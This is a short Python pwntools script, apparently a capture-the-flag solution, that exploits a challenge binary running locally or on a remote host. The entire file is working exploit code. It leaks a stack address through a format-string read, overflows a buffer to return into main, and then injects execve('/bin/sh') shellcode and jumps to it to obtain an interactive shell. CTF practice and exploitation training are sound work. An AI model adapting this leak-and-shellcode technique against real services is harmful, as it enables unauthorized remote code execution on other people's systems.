from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./chall_patched"
exe = context.binary = ELF(_path, checksec=False)
libc = ELF("./libc.so.6", checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

def p(_data, _arch = 64, endian = 'little'):
    switcher = {
        64: p64(_data & 0xffffffffffffffff, endian),
        32: p32(_data & 0xffffffff, endian),
        16: p16(_data & 0xffff, endian),
        8:  p8(_data & 0xff, endian)
    }
    return switcher[_arch]

chall = conn()

def _sendline(_rgx, _data):
    chall.sendlineafter(_rgx, _data)

def check():
    chall.interactive()
    exit()

def main():
    _call_rax = 0x40060e
    _main = 0x400616
    payload = b'|%17$p|\x00' * (0x30 >> 3) + p(0x601800) + p(0xdeadbeef) * 2 + p(_main)
    _sendline(b'<Insert prompt here>:', payload)
    chall.recvuntil(b'|')
    _stack = int(chall.recvuntil(b'|')[:-1], 16)
    log.info("Stack: " + hex(_stack))
    _target = _stack - 0x120
    payload = asm(shellcraft.execve(b'/bin/sh', 0, 0))
    payload += b'\x00' * (0x30 - len(payload)) + p(0x601800) + p(0xdeadbeef) * 2 + p(_target)
    _sendline(b'<Insert prompt here>:', payload)
    check()

if __name__ == "__main__":
    main()
